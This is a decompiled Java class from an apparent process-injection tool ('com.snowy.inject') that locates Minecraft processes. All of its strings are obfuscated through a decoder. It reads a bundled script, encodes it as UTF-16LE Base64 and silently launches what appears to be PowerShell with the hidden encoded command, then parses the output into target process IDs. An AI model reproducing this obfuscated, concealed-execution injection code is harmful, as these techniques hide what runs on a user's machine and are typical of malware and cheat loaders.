package com.snowy.inject;

import com.snowy.auth.S;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.concurrent.TimeUnit;
import java.util.function.Consumer;

final class MinecraftFinder {
   private MinecraftFinder() {
   }

   static List<String> find(Consumer<String> var0) throws Exception {
      if (!System.getProperty(S.d("inumvOmjKSGlqGcbo5I=", -807299250), "").startsWith(S.d("TJ11IxmmUv+mPt1tDLI=", -856288549))) {
         throw new IllegalStateException(
            S.d(
               "UNU9zM5fUzEYSAehFF88xsUzvLybLvz/G97EotXw8bsy6sRux83slB/O9vlxypNqqGxe4Rluy3CB8gZ4ihs+T5WTY2QFoZdkXGMf63TN3NLzVKVkvxZ3fdiXtu1St1pVfsdK2Lh2cjYjmTm3c9BgJxjDzGnw04++N4UZ72WI",
               -934857581
            )
         );
      }

      InputStream var2 = MinecraftFinder.class.getResourceAsStream(S.d("S4CLz0UFjMi7r6u6+gsrYxLKUJ5/hGtFOoPB9eVaVs+k6arQw18=", -1068659420));
      if (var2 == null) {
         throw new IOException(
            S.d("UG3nsGeHQNsRfAOAokevgGwn8KLhwA/dYsTj2lhR4tp/UgdUw08VgQjzTA7NdGJkcbSWQrkM72qI+qjnQhyITUDp/e4TRFECg8e2WYyzcFp07Vmge7de52hb/MoQjg==", -856088242)
         );
      }

      String var1;
      try {
         var1 = readAll(var2);
      } finally {
         var2.close();
      }

      String var3 = Base64.getEncoder().encodeToString(var1.getBytes(StandardCharsets.UTF_16LE));
      String var4 = System.getenv(S.d("aO9v7babF8zkaW0wPAChaUooHPk=", 1166046006))
         + S.d("JAkcPxBilzRjqEkvtoXHI0RfRoxM5t4YfKW2oVE0EeD+EXh9FwJvFS4lP6xo7yucGXia/EQbuKDm3iR3PA7BLo5kvKT5iTQiUveUcsEKF5Czlb+XZHrxnHtvVlhG5Q==", 671978100);
      Process var5 = new ProcessBuilder(
            var4,
            S.d("qWzG7I5wGd05MJTFM3NfmBr2aQs=", 1429211458),
            S.d("4L6cMUJA0pFSpqVrPIhW4606iCkvvT3B3p85Kn3p", -1440166983),
            S.d("6tB9z6Mt5hz21DcRQBMNMAY85115A9xq", 1735351179),
            S.d("FyOtgVD2h1Hq5lg2", -830996867),
            S.d("M4MrpLw5zGsvflzyctUyQdx3rSaB9Hmue0ignL8a", 1499513096),
            var3
         )
         .redirectErrorStream(true)
         .start();
      final ByteArrayOutputStream var6 = new ByteArrayOutputStream();
      final InputStream var7 = var5.getInputStream();
      Thread var8 = new Thread(new Runnable() {
         @Override
         public void run() {
            try {
               byte[] var1x = new byte[4096];

               int var2x;
               while ((var2x = var7.read(var1x)) != -1) {
                  var6.write(var1x, 0, var2x);
               }
            } catch (IOException var3x) {
            }
         }
      }, S.d("MNDJhOLIVhDVWkXZwytcltwLjOdX/9YYs/65SV+6D4TiHzCB2WRVgw==", -932697299));
      var8.setDaemon(true);
      var8.start();

      try {
         if (!var5.waitFor(20L, TimeUnit.SECONDS)) {
            throw new IOException(
               S.d(
                  "8x93oGd92WTz2ECkwtzzM3rmhqubxzzUmKvzKjEr6KvCXWXwUxafz1Mvy8ffDkwW3qWOdAUGgvL/vqaZ4gcRV+mkVpn8l+eU1sIKnZ1/4Py/vWJHdbCAO7sS9f+rsiVrmb2GHu1llSQTgCDate0OUrXGhfiXaNCx1wOqVjaqFhpgV7bk",
                  148290233
               )
            );
         }

         var8.join(2000L);
         LinkedHashSet var9 = new LinkedHashSet();

         for (String var13 : new String(var6.toByteArray(), StandardCharsets.UTF_8).split(S.d("+IKSyA==", -2098062938))) {
            if (var13.matches(S.d("evwoCOuanKeRmxMsW2Fl2tDw3zbEiV0WNWOQ9D5i", -1059787971))) {
               var9.add(var13.substring(4));
            } else if (var13.startsWith(S.d("P7yAp1gbgD+2Dg==", 592671139))) {
               var0.accept(var13.substring(5));
            }
         }

         return new ArrayList<>(var9);
      } finally {
         if (var5.isAlive()) {
            var5.destroyForcibly();
         }
      }
   }

   private static String readAll(InputStream var0) throws IOException {
      ByteArrayOutputStream var1 = new ByteArrayOutputStream();
      byte[] var2 = new byte[4096];

      int var3;
      while ((var3 = var0.read(var2)) != -1) {
         var1.write(var2, 0, var3);
      }

      return new String(var1.toByteArray(), StandardCharsets.UTF_8);
   }
}
